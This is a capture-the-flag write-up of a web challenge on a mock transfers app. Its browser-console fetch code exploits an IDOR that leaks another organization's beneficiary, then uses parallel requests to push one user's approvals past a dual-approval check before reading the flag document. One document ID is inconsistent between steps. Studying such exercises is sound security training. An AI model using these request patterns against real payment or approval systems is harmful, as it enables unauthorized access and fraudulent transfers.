---
title: "ESIG Tech Arena CTF 2026: Transfers Desk"
description: "IDOR plus a race condition on a dual-approval endpoint."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | ESIG Tech Arena CTF 2026 |
| **Category** | Web |
| **Team** | Chibrax2000 |
| **Target** | `https://transferdesk.ctf.esig.tg` |
| **Flag** | `EthACTF{b0la_then_t0ct0u_ch_settle_01}` |
| **Solved By** | **Fendi** |

---

## Introduction

The **Transfers Desk** challenge is a security exercise focused on exploiting web application flaws. The end goal is to obtain a confidential internal document generated after a specific transfer is processed.

The solution relies on the combined exploitation of three major weaknesses:

1. A bad identifier type conversion (UUIDs turned into numbers) in the frontend code.
2. A vertical and horizontal access-control failure (IDOR) that lets us read the transfer details of other organizations.
3. A logic vulnerability of the race-condition kind, together with an incomplete approval check on the transfer-approval endpoint.

---

## 1. Creating the account

No pre-existing credentials are provided to access the application. The first step is to set up a personal workspace.

1. On the application home page, click the workspace creation button.
2. Fill in the required information: full name, organization name, email, password.
3. Then log in with these new credentials.

After authentication, the default dashboard contains one bank account, one standard beneficiary, but no transfer and no initial document.

![The default dashboard after sign-up](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_19.png)
{: .shadow .rounded-10 }

![The default accounts and beneficiary](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_20.png)
{: .shadow .rounded-10 }

---

## 2. Frontend analysis

The application's JavaScript source is reachable at the following address:

```
https://transferdesk.ctf.esig.tg/js/app.js
```

Analysing this file shows that creating a transfer goes through the `POST /api/transfers` endpoint. The frontend sending code applies the following structure:

```jsx
{
  accountId: Number(fd.get("accountId")),
  beneficiaryId: Number(fd.get("beneficiaryId")),
  amount: Number(fd.get("amount")),
  reference: fd.get("reference"),
  memo: fd.get("memo")
}
```

The major malfunction is that the `beneficiaryId` field is expected as a UUID (for example `0b279c7c-d0a8-4476-90a4-9a0d4afcdb82`). Using the `Number(...)` function turns this textual identifier into `NaN` (Not a Number).

It is this client-side conversion error that makes the UI fail with the error:

```
accountId, beneficiaryId and a positive amount are required
```

To work around this limitation, we therefore need to interact directly with the API using custom requests from the browser console.

![The UI error from the broken conversion](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_21.png)
{: .shadow .rounded-10 }

*The interface shows the error "accountId, beneficiaryId and a positive amount are required".*

---

## 3. Retrieving the authentication token

The JWT access token is stored locally in the browser storage. It can be retrieved from the console:

```jsx
localStorage.getItem("clearpath_token")
```

To make the following console requests easier, a dedicated variable can be set up:

```jsx
const token = localStorage.getItem("clearpath_token");
```

Every request sent to the API will need to include the proper authorization header:

```
Authorization: Bearer <token>
```

![Retrieving the token from browser storage](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_22.png)
{: .shadow .rounded-10 }

---

## 4. Discovering the IDOR vulnerability

The application lets us list transfers through the `GET /api/transfers` endpoint. However, the full details of a specific transfer are retrievable through the endpoint:

```
GET /api/transfers/:id
```

The organization-membership check is insufficient on this endpoint, which is the signature of an **IDOR** (Insecure Direct Object Reference) flaw. By testing the transfer identifier incrementally from the console:

```jsx
const token = localStorage.getItem("clearpath_token");

const response = await fetch("/api/transfers/2", {
  headers: {
    Authorization: `Bearer ${token}`
  }
});

console.log(await response.json());
```

*Running the request above in the console, with the JSON result displayed.*

![The leaked transfer details from another organization](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_23.png)
{: .shadow .rounded-10 }

Inspecting the response for the targeted transfer reveals sensitive data belonging to another entity:

```json
{
  "beneficiaryId": "0b887180-137e-4b69-a4fb-12cf344be27e",
  "beneficiaryName": "CH-SETTLE-01 · Central Clearing Window",
  "beneficiaryCategory": "settlement_window",
  "requiredApprovals": 2
}
```

The identified beneficiary (`0b887180-137e-4b69-a4fb-12cf344be27e`) is tied to the `settlement_window` category. This category is critically interesting because its use triggers the generation of a special internal document during final processing.

---

## 5. Creating a special transfer

Even though this beneficiary belongs to a third-party organization, the API accepts its UUID when initializing a new transfer inside our own workspace.

First, the local bank account identifier is retrieved through the `GET /api/accounts` endpoint.

*The `GET /api/accounts` request and its response containing the `accountId`.*

![The accounts response with the accountId](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_24.png)
{: .shadow .rounded-10 }

Then the transfer is submitted directly in JavaScript:

```jsx
const token = localStorage.getItem("clearpath_token");

const response = await fetch("/api/transfers", {
  method: "POST",
  headers: {
    "Content-Type": "application/json",
    Authorization: `Bearer ${token}`
  },
  body: JSON.stringify({
    accountId: 124,
    beneficiaryId: "0b887180-137e-4b69-a4fb-12cf344be27e",
    amount: 1,
    reference: "FLAG-TRANSFER",
    memo: "settlement window release"
  })
});

const data = await response.json();
console.log(data);
```

*Running the POST request above, with the response showing the created transfer.*

![The created transfer in a pending state](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_25.png)
{: .shadow .rounded-10 }

The API response assigns an identifier to the new transfer. This transfer is in a pending state and requires two approvals.

---

## 6. Bypassing the dual approval

The endpoint responsible for approval is structured as follows:

```
POST /api/transfers/:id/approve
```

The server increments the approval counter without strictly validating the uniqueness of the distinct approvers. Although the `uniqueApprovers` field stays fixed at 1, the `currentApprovals` field grows with each call received.

It is enough to send a set of simultaneous requests to satisfy the required numeric threshold:

```jsx
const token = localStorage.getItem("clearpath_token");

const requests = Array.from({ length: 8 }, () =>
  fetch("/api/transfers/157/approve", {
    method: "POST",
    headers: {
      Authorization: `Bearer ${token}`
    }
  })
);

await Promise.all(requests);
```

*Running the 8 parallel requests in the console.*

After these parallel requests run, the transfer state is updated:

```json
{
  "status": "approved",
  "requiredApprovals": 2,
  "currentApprovals": 8,
  "uniqueApprovers": 1
}
```

*The final response confirms `"status": "approved"`.*

![The transfer now approved](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_26.png)
{: .shadow .rounded-10 }

The numeric condition is thus satisfied, which lets us bypass the multi-user restriction.

---

## 7. Processing the transfer and reading the document

Once the transfer is validated, the next step is to trigger its processing through the processing endpoint:

```jsx
const response = await fetch("/api/transfers/157/process", {
  method: "POST",
  headers: {
    Authorization: `Bearer ${token}`
  }
});

const data = await response.json();
console.log(data);
```

*Running the processing request, with the response containing a `documentId`.*

![The processing response with the documentId](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_27.png)
{: .shadow .rounded-10 }

The API response returns the identifier of the newly generated internal document:

```json
{
  "documentId": 55
}
```

Finally, reading the document is done by sending a targeted request to the documents endpoint:

```jsx
const response = await fetch("/api/documents/70", {
  headers: {
    Authorization: `Bearer ${token}`
  }
});

console.log(await response.json());
```

*The final document response containing the flag.*

![The document response, part 1](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_28.png)
{: .shadow .rounded-10 }

![The document response, part 2](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_29.png)
{: .shadow .rounded-10 }

The content of the retrieved document exposes the sought classification along with the final flag:

```
Classification: settlement window release
Control seal (internal use only):
EthACTF{b0la_then_t0ct0u_ch_settle_01}
```

**And there it is! The FLAG appears!**

```
EthACTF{b0la_then_t0ct0u_ch_settle_01}
```

---

## Summary of the identified vulnerabilities

| Vulnerability | Description |
| --- | --- |
| IDOR (Insecure Direct Object Reference) | Transfer resources can be read through a numeric identifier without strict validation of membership in the logged-in user's organization. |
| Insufficient reference validation | The API allows the use of an external `beneficiaryId` attached to another organizational entity. |
| Race condition / incomplete uniqueness check | The server validates the overall approval volume without ensuring the uniqueness of the different approvers, letting a single user validate a process that is supposed to require several validations. |

---

## Conclusion

**Challenge successfully solved by Fendi.**

Thanks for reading!

![Closing screenshot, part 1](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_30.png)
{: .shadow .rounded-10 }

![Closing screenshot, part 2](/assets/img/posts/esig-tech-arena-2026/esig-transfers-desk/image_31.png)
{: .shadow .rounded-10 }

---

*Challenge solved by **Fendi***
